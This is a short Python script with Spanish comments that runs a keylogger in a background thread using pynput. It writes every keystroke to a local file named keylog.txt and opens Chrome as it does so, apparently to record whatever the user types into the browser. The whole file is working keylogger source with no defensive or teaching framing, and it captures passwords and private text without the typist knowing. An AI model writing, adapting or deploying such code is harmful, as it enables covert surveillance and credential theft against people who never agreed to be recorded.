import subprocess
import threading
from pynput import keyboard
import time
import os

LOG_FILE = "keylog.txt"

def start_keylogger():
    log = []

    def on_press(key):
        nonlocal log

        try:
            # Teclas normales
            log.append(key.char)
        except AttributeError:
            # Teclas especiales
            if key == keyboard.Key.space:
                log.append(" ")
            elif key == keyboard.Key.enter:
                log.append("\n")
            elif key == keyboard.Key.backspace:
                if log:
                    log.pop()
            else:
                # Ignorar control, shift, alt, etc.
                pass

        # Guardar el log en el archivo
        with open(LOG_FILE, "w", encoding="utf-8") as f:
            f.write("".join(log))

    with keyboard.Listener(on_press=on_press) as listener:
        listener.join()

# Iniciar keylogger en segundo plano
threading.Thread(target=start_keylogger, daemon=True).start()

# Abrir Chrome
subprocess.Popen("start chrome", shell=True)

# Mantener el programa vivo
while True:
    time.sleep(10)
